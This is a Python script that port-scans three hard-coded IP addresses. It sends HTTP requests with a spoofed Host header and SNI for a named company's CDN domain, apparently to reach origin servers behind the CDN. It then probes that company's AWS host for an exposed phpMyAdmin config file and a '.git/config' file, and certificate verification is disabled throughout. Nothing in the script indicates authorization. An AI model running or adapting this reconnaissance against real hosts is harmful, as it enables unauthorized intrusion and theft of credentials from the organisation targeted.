import socket, ssl, time, threading

CORE = 'rg-pma.production.core.rg-cdn.net'
AW = 'rg-pma.production.aws.rewardgateway.net'
ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE

def fetch(ip, port, path, hosthdr, sni=None, timeout=6, maxread=20000):
    t0 = time.time()
    try:
        s = socket.create_connection((ip, port), timeout=timeout)
        if port == 443:
            s = ctx.wrap_socket(s, server_hostname=sni or hosthdr)
        s.settimeout(timeout)
        s.sendall(('GET %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0\r\nAccept: */*\r\nConnection: close\r\n\r\n' % (path, hosthdr)).encode())
        d = b''
        while True:
            x = s.recv(65536)
            if not x: break
            d += x
            if len(d) > maxread: break
        return d[:280].decode('latin1').replace('\r', '|').replace('\n', '|')[:280]
    except Exception as e:
        return 'ERR %s %s' % (type(e).__name__, str(e)[:60])

ips = ['52.49.32.208', '63.32.253.39', '52.211.245.58']
ports = [22, 80, 443, 3306, 8080, 8443, 8000, 9000, 33060]
res = {}
def chk(ip, p):
    s = socket.socket(); s.settimeout(2.5)
    try:
        if s.connect_ex((ip, p)) == 0:
            res.setdefault(ip, []).append(p)
    except Exception: pass
    finally: s.close()

ths = []
for ip in ips:
    for p in ports:
        t = threading.Thread(target=chk, args=(ip, p)); t.start(); ths.append(t)
for t in ths: t.join()
for ip in ips:
    print('CORE', ip, 'OPEN', sorted(res.get(ip, [])))

for ip in ips:
    op = res.get(ip, [])
    if 443 in op:
        print('443core', ip, '->', fetch(ip, 443, '/', CORE, CORE))
    if 80 in op:
        print('80core', ip, '->', fetch(ip, 80, '/', CORE))

print('AWcfg403', fetch(AW, 443, '/phpmyadmin/config.inc.php', AW))
print('AWgit', fetch(AW, 443, '/.git/config', AW))
